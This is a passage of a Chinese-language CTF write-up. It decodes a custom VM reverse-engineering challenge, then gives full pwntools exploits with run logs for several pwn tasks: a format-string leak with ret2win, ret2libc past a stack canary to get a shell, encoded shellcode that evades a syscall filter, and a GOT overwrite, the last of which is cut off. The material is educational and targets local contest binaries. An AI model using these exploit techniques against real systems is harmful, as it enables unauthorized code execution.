    context[2] = pc + 2;
    *((_BYTE *)context + v12) ^= bytecode[pc + 1];
    return 1;
  }
```

ABI：`[05][reg][imm]`

- 语义：寄存器立即数异或

#### VM XOR REG

```c
      if ( (_BYTE)n82 == 0x83 )
      {
        pc = context[2];
        context[2] = pc + 1;
        v8 = bytecode[pc];
        context[2] = pc + 2;
        *((_BYTE *)context + v8) ^= *((_BYTE *)context + bytecode[pc + 1]);
        return 1;
      }
```

ABI：`[06][reg][reg]`

- 语义：寄存器与寄存器异或

#### VM CMP

```c
    if ( (_BYTE)branch == 0x94 )
    {
      pc = context[2];
      context[2] = pc + 1;
      v8 = bytecode[pc];
      context[2] = pc + 2;
      *((_BYTE *)context + 12) = bytecode[pc + 1] == *((_BYTE *)context + v8);
      return 1;
    }
```

在这个 handler 中的最后 `*((_BYTE *)context + 12) = bytecode[op + 1] == *((_BYTE *)context + v8)` 大致为 `vflag = a1 == a2`。

上面应该是取两个寄存器，所以这个就是 cmp 指令了。

ABI：`[0x7][reg_idx][imm]`

- `context_bytes[reg_idx]` 是**字节寄存器**
- `context_bytes[12]` 是**标志寄存器**
- 注意是**相等**比较，结果为 1

#### VM JZ

```c
    if ( (_BYTE)branch == 0xA7 )
    {
      pc = context[2];
      context[2] = pc + 1;
      result = 1;
      if ( !*((_BYTE *)context + 12) )
      {
        context[2] = bytecode[pc];
        return 1;
      }
      return result;
    }
```

ABI：`[0x8][target]`

- `vflag` 为**零**则跳转
- `target` 为 0-255 的立即数

#### VM STORE

```c
  if ( (_BYTE)branch == 0xB2 )
  {
    pc = context[2];
    context[2] = pc + 1;
    v10 = bytecode[pc];
    Buf1[(unsigned __int8)(*((_BYTE *)context + v10))++] = *((_BYTE *)context + 2);
    return 1;
  }
```

ABI：`[0x9][pos_reg_idx]`

`Buf1[context_bytes[pos_reg_idx]++] = context_bytes[2];`

- `Buf1` 是**输出缓冲区**
- `context_bytes[2]` 是**值寄存器**
- `context_bytes[v10]` 是一个**写指针**，由操作数选择，自增
- 写进去后指针 +1

#### VM CHECK

```c
  if ( (_BYTE)branch != 0xCE )
    goto LABEL_14;
result = memcmp(Buf1: Buf1, Buf2: &Buf2_, Size: 0x18u);
  if ( result )
  {
    *((_BYTE *)context + 13) = 0;
    return 0;
  }
  else
  {
    *((_BYTE *)context + 13) = 1;
  }
```

ABI：`[0xFF]`

- 检查两个 Buf 是否相等，如果相等就设置成功标志 `*((_BYTE *)context + 13) = 1`

#### VMContext

最后我们可以确认完整的 vmcontext，并导入 IDA：

```c
00000000 struct vmcontext // sizeof=0x14
00000000 {
00000000     uint8_t r[8];
00000008     uint32_t pc;
0000000C     uint8_t flag;
0000000D     uint8_t halted;                     // XREF: sub_1400015C6:loc_1400016A0/w
0000000E     uint8_t _pad[2];
00000010     uint32_t reserved_10;
00000014 };
```

![](https://img.halfcity.top/2026/12/14/e6453d34527cc525bdbcda828e5c89b8.avif)

可以看到程序变的清爽了很多，不过早该这么做的，但是由于这里的 vmcontext 没有模拟栈实现相对简单，就直接瞪眼看了。

#### **Instructions**

最后我们得到了这个虚拟机的完整指令集：

| opcode | 长度 | 格式           | 语义                       |
| :----- | :--- | :------------- | :------------------------- |
| `0x00` | 1    | `[00]`         | halt（halted=0）           |
| `0x01` | 3    | `[01][r][imm]` | `reg[r] = imm`             |
| `0x02` | 3    | `[02][r][ri]`  | `reg[r] = Str[reg[ri]]`    |
| `0x03` | 3    | `[03][r][imm]` | `reg[r] += imm`            |
| `0x04` | 3    | `[04][r][imm]` | `reg[r] -= imm`            |
| `0x05` | 3    | `[05][r][imm]` | `reg[r] ^= imm`            |
| `0x06` | 3    | `[06][r1][r2]` | `reg[r1] ^= reg[r2]`       |
| `0x07` | 3    | `[07][r][imm]` | `flag = (reg[r] == imm)`   |
| `0x08` | 2    | `[08][target]` | `if (!flag) pc = target`   |
| `0x09` | 2    | `[09][rp]`     | `Buf1[reg[rp]++] = reg[2]` |
| `0xFF` | 1    | `[FF]`         | `memcmp(Buf1, Buf2_, 24)`  |

#### **Parser**

我们将字节码 dump 出来准备反虚拟化：

![](https://img.halfcity.top/2026/12/14/92e2991ee082bd223f7bd13d2b41bd04.avif)

我们基于上述的发现完成解析器：

```py
BYTECODE = [
    0x01,0x00,0x00, 0x01,0x01,0x55, 0x02,0x02,0x00, 0x06,0x02,0x01,
    0x03,0x02,0x12, 0x06,0x02,0x00, 0x09,0x00, 0x07,0x00,0x18,
    0x08,0x06, 0x01,0x07,0x01, 0xFF,
]

LEN = {0x00:1,0x01:3,0x02:3,0x03:3,0x04:3,0x05:3,0x06:3,0x07:3,0x08:2,0x09:2,0xFF:1}

pc = 0
while pc < len(BYTECODE):
    op = BYTECODE[pc]
    b = BYTECODE[pc:pc+LEN[op]]
    if   op == 0x00: s = "HALT"
    elif op == 0x01: s = f"MOV   r{b[1]}, {b[2]:#04x}"
    elif op == 0x02: s = f"LOAD  r{b[1]}, MEM[r{b[2]}]"
    elif op == 0x03: s = f"ADD   r{b[1]}, {b[2]:#04x}"
    elif op == 0x04: s = f"SUB   r{b[1]}, {b[2]:#04x}"
    elif op == 0x05: s = f"XOR   r{b[1]}, {b[2]:#04x}"
    elif op == 0x06: s = f"XOR   r{b[1]}, r{b[2]}"
    elif op == 0x07: s = f"CMP   r{b[1]}, {b[2]:#04x}"
    elif op == 0x08: s = f"JZ    {b[1]:#04x}"
    elif op == 0x09: s = f"STORE MEM[r{b[1]}++], r2"
    elif op == 0xFF: s = "CHECK"
    print(f"{pc:04x}: {s}")
    pc += LEN[op]

```

#### Assembly

解析器输出如下：

```asm
> python parser.py
0000: MOV   r0, 0x00
0003: MOV   r1, 0x55
0006: LOAD  r2, MEM[r0]
0009: XOR   r2, r1
000c: ADD   r2, 0x12
000f: XOR   r2, r0
0012: STORE MEM[r0++], r2
0014: CMP   r0, 0x18
0017: JZ    0x06
0019: MOV   r7, 0x01
001c: CHECK
```

```c
out[i] = (((in[i] ^ 0x55) + 0x12) & 0xFF) ^ i
```

可以看到有些指令从未使用。

这里对输入逐字节进行了如上变换，是一个简单的异或加密。

其中 LOAD 指令调用的 MEM 是 Str1 而 STORE 指令调用的 MEM 是 Buf。

解密脚本如下：

```py
buf = [0x45, 0x4A, 0x44, 0x47, 0x44, 0x1C, 0x24, 0x24,
       0x11, 0x25, 0x22, 0x3B, 0x10, 0x34, 0x4C, 0x13,
       0x52, 0x57, 0x2A, 0x2D, 0x08, 0x20, 0x5C, 0x2D]

flag = bytes((((b ^ i) - 0x12) & 0xFF) ^ 0x55 for i, b in enumerate(buf))
print(flag.decode())
```

输出如下：

```txt
> python decrypt.py
flag{REDROCK_re_easy_vm}
```

```txt
flag{REDROCK_re_easy_vm}
```

## Pwn

### **[签到]用nc交个朋友吧**

> nc一下就给flag哦
>
> 出题人：sanqian

![](https://img.halfcity.top/2026/12/14/8864b90ab772aadda13ebc14cb0a596a.avif)

flag{redrock_pVVn_welc0me_y0u_j1on}

### [简单] 苹果pie

> 来来来尝尝新鲜出炉的苹果pie
>
> 出题人：sanqian

![](https://img.halfcity.top/2026/12/14/ee6527e56a63157f7541dfc8563c1fba.avif)

![](https://img.halfcity.top/2026/12/14/ced8802f513075debe4ec05d25802ce6.avif)

![](https://img.halfcity.top/2026/12/14/1a6be8c0367e425a8c2a9a656619e5fa.avif)

![](https://img.halfcity.top/2026/12/14/269d92da93b9b2e29bf0bb91a3a760a9.avif)

strfmt 泄露基址随后 ret2win。

通过 `%n$p` 可以泄露栈上的地址，实测 ask 的 ret 在 `%25$p`。

![](https://img.halfcity.top/2026/12/14/c5e839999a024d0637ceee66d193b827.avif)

减去偏移即可算出基址，随后把基址加上 prize 的偏移即可得到 prize 的地址：

#### EXP

```py
from pwn import *

exe = ELF("./pie")

context.binary = exe
context.arch = "amd64"
context.gdb_binary = "pwndbg"
context.log_level = "debug"

def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r)
    else:
        r = remote("127.0.0.1", 39225)

    return r

io = conn()

def send(data):
    global io

    log.info(f"sending payload: {data}")
    io.send(data)
    log.success("payload sent")

def sendline(data):
    global io

    log.info(f"sending payload: {data}")
    io.sendline(data)
    log.success("payload sent")

def interactive():
    global io

    log.info("try to interactive with target...")
    io.interactive()

def main():
    global io

    io.recvuntil(b'Nickname: ')
    io.sendline(b'%25$p')
    leaked = io.recvline().strip()
    leaked_ret = int(leaked, 16)
    log.success(f'leaked_ret = {hex(leaked_ret)}')

    base = leaked_ret - 0x14B1
    prize_addr = base + 0x12B1
    log.success(f'base = {hex(base)}, prize = {hex(prize_addr)}')

    io.recvuntil(b'Jump to (hex): ')
    io.sendline(hex(prize_addr).encode())

    interactive()


if __name__ == "__main__":
    main()
```

```bash
❯ python exp.py
[*] '/home/halfcity/Desktop/Pie/pie'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
[+] Opening connection to 127.0.0.1 on port 39225: Done
[DEBUG] Received 0xa bytes:
    b'Nickname: '
[DEBUG] Sent 0x6 bytes:
    b'%25$p\n'
[DEBUG] Received 0x1e bytes:
    b'0x55a81821c4b1\n'
    b'Jump to (hex): '
[+] leaked_ret = 0x55a81821c4b1
[+] base = 0x55a81821b000, prize = 0x55a81821c2b1
[DEBUG] Sent 0xf bytes:
    b'0x55a81821c2b1\n'
[*] try to interactive with target...
[*] Switching to interactive mode
[DEBUG] Received 0x2b bytes:
    b'flag{366b201f-bba9-4c5a-c3a6-117c77d9de21}\n'
flag{366b201f-bba9-4c5a-c3a6-117c77d9de21}
[*] Got EOF while reading in interactive
$
[*] Interrupted
[*] Closed connection to 127.0.0.1 port 39225
```

```txt
flag{366b201f-bba9-4c5a-c3a6-117c77d9de21}
```

### **[简单]金丝雀是什么？能吃吗**

> “啾啾啾？”——不要打扰它啊喂！
>
> 出题人：foryou

![](https://img.halfcity.top/2026/12/14/5e1eaec55a0d34b88e6939d611cdab64.avif)

![](https://img.halfcity.top/2026/12/14/406089bede9a59cc37ced0a0e46e134a.avif)

`0x71a0550ef99b2000`  以 0x00 结尾并出现了两次，那么这个应该就是 canary，中间夹着的是 RBP。

现在我们可以控制执行流，可以泄露基址，但是有 NX 并且没有 syscall。

有格式化字符串可以泄露 libc 函数地址，考虑 ret2libc。

```bash
❯ ./eat
%42$llx.%43$llx.%44$llx.%45$llx.%46$llx.%47$llx.%48$llx.%49$llx.%50$llx.%51$llx.%52$llx.%53$llx.%54$llx.%55$llx.%56$llx.%57$llx.%58$llx.%59$llx.%60$llx.%61$llx.
0.c85a16948f900f00.7ffd127e3188.7f74b40fcfba.7ffd127e3140.561f7d0db390.1b42ee000.7ffd127e3188.7ffd127e3170.7f74b430b83f.0.19d2d050ca3558a9.1.7f74b4325000.7ffd127e3198.561f7d0ddd90.19d2d050c9c558a9.18c19cb337c158a9.7ffd00000000.0.
^C

❯ nc 127.0.0.1 33297
%45$llx
7f0fbf029d90
```

`c85a16948f900f00` 是 canary，`7ffd127e3188` 是 main ret，`7f74b40fcfba` 就是 libc main ret 了。

![](https://img.halfcity.top/2026/12/14/0e8b83ec79dee7adfc9cf8b2cbed4d22.avif)

![](https://img.halfcity.top/2026/12/14/af8bb37744c390f48e35cfb4219b76f6.avif)

接下来就开始拼运气了，我们先试试第一个结果。

通过泄露的 libc 基址获取 system 函数，并将 /bin/sh 传递到 rdi，最后记得栈对齐然后 ret2system。

#### EXP

```py
from pwn import *

exe = ELF("./eat")

context.binary = exe
context.arch = "amd64"
context.gdb_binary = "pwndbg"
context.log_level = "debug"

def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r)
    else:
        r = remote("127.0.0.1", 33297)

    return r

io = conn()

def send(data):
    global io

    log.info(f"sending payload: {data}")
    io.send(data)
    log.success("payload sent")

def sendline(data):
    global io

    log.info(f"sending payload: {data}")
    io.sendline(data)
    log.success("payload sent")

def interactive():
    global io

    log.info("try to interactive with target...")
    io.interactive()

def main():
    global io

    io.sendline(b'%39$llx.%45$llx')
    line = io.recvline().strip()
    canary_s, libc_s = line.split(b'.')
    canary = int(canary_s, 16)
    libc_leak = int(libc_s, 16)

    log.success(f'canary    = {hex(canary)}')
    log.success(f'libc leak = {hex(libc_leak)}')

    libc_start_main_ret = 0x29d90
    system_off          = 0x50d70
    binsh_off           = 0x1d8678
    pop_rdi_off         = 0x2a3e5
    ret_off             = 0x2a3e6

    libc_base = libc_leak - libc_start_main_ret
    system    = libc_base + system_off
    binsh     = libc_base + binsh_off
    pop_rdi   = libc_base + pop_rdi_off
    ret       = libc_base + ret_off

    log.success(f'libc_base = {hex(libc_base)}')
    log.success(f'system    = {hex(system)}')
    log.success(f'binsh     = {hex(binsh)}')

    payload  = b'A' * 264
    payload += p64(canary)
    payload += p64(0)
    payload += p64(ret)
    payload += p64(pop_rdi)
    payload += p64(binsh)
    payload += p64(system)

    io.send(payload)

    interactive()


if __name__ == "__main__":
    main()
```

```bash
❯ python exp.py
[*] '/home/halfcity/Desktop/canary/eat'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
[+] Opening connection to 127.0.0.1 on port 33297: Done
[DEBUG] Sent 0x10 bytes:
    b'%39$llx.%45$llx\n'
[DEBUG] Received 0x1e bytes:
    b'c014623c389a2700.7f8defe29d90\n'
[+] canary    = 0xc014623c389a2700
[+] libc leak = 0x7f8defe29d90
[+] libc_base = 0x7f8defe00000
[+] system    = 0x7f8defe50d70
[+] binsh     = 0x7f8deffd8678
[DEBUG] Sent 0x138 bytes:
    00000000  41 41 41 41  41 41 41 41  41 41 41 41  41 41 41 41  │AAAA│AAAA│AAAA│AAAA│
    *
    00000100  41 41 41 41  41 41 41 41  00 27 9a 38  3c 62 14 c0  │AAAA│AAAA│·'·8│<b··│
    00000110  00 00 00 00  00 00 00 00  e6 a3 e2 ef  8d 7f 00 00  │····│····│····│····│
    00000120  e5 a3 e2 ef  8d 7f 00 00  78 86 fd ef  8d 7f 00 00  │····│····│x···│····│
    00000130  70 0d e5 ef  8d 7f 00 00                            │p···│····│
    00000138
[*] try to interactive with target...
[*] Switching to interactive mode
$ ls
[DEBUG] Sent 0x3 bytes:
    b'ls\n'
[DEBUG] Received 0x74 bytes:
    b'app\n'
    b'bin\n'
    b'boot\n'
    b'dev\n'
    b'etc\n'
    b'flag\n'
    b'home\n'
    b'lib\n'
    b'lib32\n'
    b'lib64\n'
    b'libx32\n'
    b'media\n'
    b'mnt\n'
    b'opt\n'
    b'proc\n'
    b'root\n'
    b'run\n'
    b'sbin\n'
    b'srv\n'
    b'start.sh\n'
    b'sys\n'
    b'tmp\n'
    b'usr\n'
    b'var\n'
app
bin
boot
dev
etc
flag
home
lib
lib32
lib64
libx32
media
mnt
opt
proc
root
run
sbin
srv
start.sh
sys
tmp
usr
var
$ cat /flag
[DEBUG] Sent 0xa bytes:
    b'cat /flag\n'
[DEBUG] Received 0x2b bytes:
    b'flag{n3Xt-gEn_5CAl1ng_SErV1ce_SYStEm6e0223}'
flag{n3Xt-gEn_5CAl1ng_SErV1ce_SYStEm6e0223}$
```

运气不错

```txt
flag{n3Xt-gEn_5CAl1ng_SErV1ce_SYStEm6e0223}
```

### [中等]好的坏的shellcode

![](https://img.halfcity.top/2026/12/14/9ff13e1f982a0e68882a26ea3ca80826.avif)

上来就分配了一页 RWX 的内存，这题应该就是考 ret2shellcode 了。

![](https://img.halfcity.top/2026/12/14/54ac93289204b6ac7bfcbf6f5fedf01c.avif)

![](https://img.halfcity.top/2026/12/14/41afab3a997f6f17e4df62ebb85f95f6.avif)

```c
__int64 sub_40120C()
{
  return ((__int64(void))qword_404050)();
}
```

```c
__int64 sub_401228()
{
  __int64 result; // rax
  __int64 p_mmap_1[8]; // [rsp+0h] [rbp-50h] BYREF
  _BYTE *p_mmap; // [rsp+40h] [rbp-10h]
  int i; // [rsp+4Ch] [rbp-4h]

  if ( (int)readline(fd: 0, p_mmap: ::p_mmap, n256: 0x100u) < 0 )
    _exit(status: 1);
  p_mmap = (_BYTE *)::p_mmap;
  for ( i = 0; i <= 254; ++i )
  {
    if ( p_mmap[i] == '\x0F' && p_mmap[i + 1] == '\x05' )
      _exit(status: 1);
  }
  result = readline(fd: 0, p_mmap: (__int64)p_mmap_1, n256: 0x100u);
  if ( (int)result < 0 )
    _exit(status: 1);
  return result;
}
```

这里能找到几个工具函数，所以大致的 ROP 应该就是利用 stage1 跳 stage2 写 mmap 最后执行。

这里需要绕过 syscall 的检测，我们使用 pwnlib.encoders 即可。

#### EXP

```py
from pwn import *

import pwnlib.encoders

exe = ELF("./double")

context.binary = exe
context.arch = "amd64"
context.gdb_binary = "pwndbg"
context.log_level = "debug"

def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r)
    else:
        r = remote("127.0.0.1", 46631)

    return r

io = conn()

def send(data):
    global io

    log.info(f"sending payload: {data}")
    io.send(data)
    log.success("payload sent")

def sendline(data):
    global io

    log.info(f"sending payload: {data}")
    io.sendline(data)
    log.success("payload sent")

def interactive():
    global io

    log.info("try to interactive with target...")
    io.interactive()

def main():
    global io

    stage2_addr = 0x401228
    exe_mmap_addr = 0x40120C
    p_mmap_addr = 0x404050

    encoded_payload = pwnlib.encoders.encode(asm(shellcraft.sh()), avoid=b'\x0f\x05')

    payload1 = b"A" * 72
    payload1 += p64(stage2_addr)
    payload1 = payload1.ljust(0x100, b'\x90')

    payload2 = encoded_payload.ljust(0x100, b'\x90')

    payload3 = b"B" * 0x58 + p64(exe_mmap_addr)
    payload3 = payload3.ljust(0x100, b'\x90')

    send(payload1)

    send(payload2)

    send(payload3)

    interactive()

if __name__ == "__main__":
    main()
```

输出如下：

```bash
❯ python exp.py
[*] '/home/halfcity/Desktop/shellcode/double'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
[+] Opening connection to 127.0.0.1 on port 46631: Done
[DEBUG] cpp -Wno-unused-command-line-argument -C -nostdinc -undef -P -I/usr/lib/python3/dist-packages/pwnlib/data/includes
[DEBUG] Assembling
    .section .shellcode,"awx"
    .global _start
    .global __start
    _start:
    __start:
    .intel_syntax noprefix
    .p2align 0
        /* execve(path='/bin///sh', argv=['sh'], envp=0) */
        /* push b'/bin///sh\x00' */
        push 0x68
        mov rax, 0x732f2f2f6e69622f
        push rax
        mov rdi, rsp
        /* push argument array ['sh\x00'] */
        /* push b'sh\x00' */
        push 0x1010101 ^ 0x6873
        xor dword ptr [rsp], 0x1010101
        xor esi, esi /* 0 */
        push rsi /* null terminate */
        push 8
        pop rsi
        add rsi, rsp
        push rsi /* 'sh\x00' */
        mov rsi, rsp
        xor edx, edx /* 0 */
        /* call execve() */
        push 59 /* 0x3b */
        pop rax
        syscall
[DEBUG] Using cached assembly output from '/home/halfcity/.cache/.pwntools-cache-3.13/asm-cache/99cb4b07dea4b242573197a57eaac16709adb122'
[*] sending payload: b'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA(\x12@\x00\x00\x00\x00\x00\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90'
[DEBUG] Sent 0x100 bytes:
    00000000  41 41 41 41  41 41 41 41  41 41 41 41  41 41 41 41  │AAAA│AAAA│AAAA│AAAA│
    *
    00000040  41 41 41 41  41 41 41 41  28 12 40 00  00 00 00 00  │AAAA│AAAA│(·@·│····│
    00000050  90 90 90 90  90 90 90 90  90 90 90 90  90 90 90 90  │····│····│····│····│
    *
    00000100
[+] payload sent
[*] sending payload: b"H\x8d5\xf9\xff\xff\xffH\x83\xc6\x1a\xfcH\x89\xf7\xac\x93\xac(\xd8\xaa\x80\xeb\xacu\xf55\x9f\xd8@:\x82\xc4|\xf8'<\x9e\xd4=\xf0^KzDs\xfa)c\xd6\x88\xd8\xeb3\x1a\xa3\xd8\xbfq\xd9w\xe9\x89\xf2\xc0\xc1\xdb\xdc\x81\x02\xe9\x1d\xe3\x07\x1a\x1b\x1f IJ\t\n[\x8c\xfe\xf4\x83\xd9\x16\x80NV`\xbe\rUyz\xfb\xe1!w\xc2\n\x1f\xa8-\x13\x8e\xbf\x12\xe4\xb3\x1d1l\xf1Ifu-2\xacN\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
[DEBUG] Sent 0x100 bytes:
    00000000  48 8d 35 f9  ff ff ff 48  83 c6 1a fc  48 89 f7 ac  │H·5·│···H│····│H···│
    00000010  93 ac 28 d8  aa 80 eb ac  75 f5 35 9f  d8 40 3a 82  │··(·│····│u·5·│·@:·│
    00000020  c4 7c f8 27  3c 9e d4 3d  f0 5e 4b 7a  44 73 fa 29  │·|·'│<··=│·^Kz│Ds·)│
    00000030  63 d6 88 d8  eb 33 1a a3  d8 bf 71 d9  77 e9 89 f2  │c···│·3··│··q·│w···│
    00000040  c0 c1 db dc  81 02 e9 1d  e3 07 1a 1b  1f 20 49 4a  │····│····│····│· IJ│
    00000050  09 0a 5b 8c  fe f4 83 d9  16 80 4e 56  60 be 0d 55  │··[·│····│··NV│`··U│
    00000060  79 7a fb e1  21 77 c2 0a  1f a8 2d 13  8e bf 12 e4  │yz··│!w··│··-·│····│
    00000070  b3 1d 31 6c  f1 49 66 75  2d 32 ac 4e  90 90 90 90  │··1l│·Ifu│-2·N│····│
    00000080  90 90 90 90  90 90 90 90  90 90 90 90  90 90 90 90  │····│····│····│····│
    *
    00000100
[+] payload sent
[*] sending payload: b'BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB\x0c\x12@\x00\x00\x00\x00\x00\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90'
[DEBUG] Sent 0x100 bytes:
    00000000  42 42 42 42  42 42 42 42  42 42 42 42  42 42 42 42  │BBBB│BBBB│BBBB│BBBB│
    *
    00000050  42 42 42 42  42 42 42 42  0c 12 40 00  00 00 00 00  │BBBB│BBBB│··@·│····│
    00000060  90 90 90 90  90 90 90 90  90 90 90 90  90 90 90 90  │····│····│····│····│
    *
    00000100
[+] payload sent
[*] try to interactive with target...
[*] Switching to interactive mode
$ env
[DEBUG] Sent 0x4 bytes:
    b'env\n'
[DEBUG] Received 0x6 bytes:
    b'PWD=/\n'
PWD=/
$ cat /flag
[DEBUG] Sent 0xa bytes:
    b'cat /flag\n'
[DEBUG] Received 0x2d bytes:
    b'flag{next_g3N-Cr3At1ng_PiP3LlnE-SYStem14d553}'
flag{next_g3N-Cr3At1ng_PiP3LlnE-SYStem14d553}$
```

```txt
flag{next_g3N-Cr3At1ng_PiP3LlnE-SYStem14d553}
```

### **[中等]什么叫函数能夺舍1**

>  在你眼中我是谁
>
>  出题人：foryou

```bash
❯ checksec one
[*] '/home/halfcity/Desktop/function/one'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

![](https://img.halfcity.top/2026/12/14/1c5e021f17ca0e16f5116ce208939ee0.avif)

```c
ssize_t logger()
{
  int index; // eax
  char buf; // [rsp+Fh] [rbp-131h] BYREF
  char v3; // [rsp+10h] [rbp-130h] BYREF
  char *format; // [rsp+130h] [rbp-10h]
  int loop; // [rsp+13Ch] [rbp-4h]

  format = &v3;
  write(fd: 1, buf: "Input: ", n: 7u);
  loop = 0;
  while ( loop <= 199 )
  {
    if ( read(fd: 0, buf: &buf, nbytes: 1u) != 1 )
      _exit(status: 0);
    if ( buf == '\n' )
      break;
    index = loop++;
    format[index] = buf;
  }
  format[loop] = 0;
  printf(format: format);
  return write(fd: 1, buf: "\n", n: 1u);
}
```

缓冲区很大无法溢出，但是这里有一个格式化字符串的漏洞，并且会被多次调用，因此我们可以得到稳定的泄露 libc 基址的能力。

然后再思考一下有了 libc 函数我们就可以定位 libc 的版本，同时我们可以利用格式化字符串实现任意地址写入。

这个程序是 `Partial RELRO` 这样我们就可以劫持 GOT 表将 printf 换成 system。

我们先测试一下：

![](https://img.halfcity.top/2026/12/14/dd2f27f4fefaaca42b03f2d8ba80c976.avif)

```txt
Input: AAAA.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p
AAAA.0x7fffac12b0af.0x64.(nil).(nil).(nil).(nil).0xa00000000000000.0x2e70252e41414141.0x70252e70252e7025.0x252e70252e70252e.0x2e70252e70252e70.0x70252e70252e7025.0x252e70252e70252e.0x2e70252e70252e70.0x70252e70252e7025.0x252e70252e70252e.0x2e70252e70252e70.0x70252e70252e7025.0x252e70252e70252e.0x400410070252e70.0xbfff0240003f.0x400000000000004.(nil).(nil).(nil).0x2.0x8000000000000006.0x7f87ba871580.0x7f87ba718168.(nil).(nil).0x7f87ba871580
```

注意到这个 `0x2e70252e41414141` 可知在参数 %9$p 处我们访问到了自己的输入缓冲区，因此 offset 为 8。

我需要一直往后找，直到找到 main 函数自己的低地址栈帧得到一个锚点，随后才可以确定 `__libc_start_main_ret` 是多少。

![](https://img.halfcity.top/2026/12/14/7b899af49016481ac9d7bb6788a227e8.avif)

`0x400788` 就是 logger 的返回地址了，我们可以在 `%47$p` 处获取，那么后面的肯定就是 `__libc_start_main_ret` 了：

![](https://img.halfcity.top/2026/12/14/741b00074e6a43dfe2de4ea1c57530bf.avif)

`0x7fd551820840` 应该就是 `__libc_start_main_ret` 的地址，我们可以看看：

![](https://img.halfcity.top/2026/12/14/b19d2d5292acfd60c4c1d391db19759a.avif)

找一下 printf@got.plt 的地址：

![](https://img.halfcity.top/2026/12/14/b2d6a53748868118fb0c0c857987e118.avif)

一切就绪了，可以写 EXP了。

先泄露 libc 的地址，然后计算 system 函数并通过格式化字符串写 GOT 劫持 printf 即可。

#### EXP

```py
from pwn import *

exe = ELF("./one")

context.binary = exe
context.arch = "amd64"
context.gdb_binary = "pwndbg"
context.log_level = "debug"

def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r)
    else:
        r = remote("127.0.0.1", 43131)

    return r

io = conn()

def send(data):
    global io

    log.info(f"sending payload: {data}")
    io.send(data)
    log.success("payload sent")

def sendline(data):
    global io

    log.info(f"sending payload: {data}")
    io.sendline(data)
    log.success("payload sent")

def interactive():
    global io

    log.info("try to interactive with target...")
    io.interactive()

def main():
    global io

    io.recvuntil(b"Input: ")

    sendline("%49$p")
    data = io.recvuntil(b"Input: ")

    leak = int(data.split(b"\n")[0], 16)
    log.success(f"leak = {leak:#x}")

    libc = leak - 0x20840
    log.success(f"libc = {libc:#x}")

    printf_got = 0x601028
    system = libc + 0x453a0
    fmt_offset = 8

    log.success(f"system = {system:#x}")

    payload = fmtstr_payload(
        offset=fmt_offset,
        writes={printf_got: system},
        numbwritten=0,
        write_size='byte'
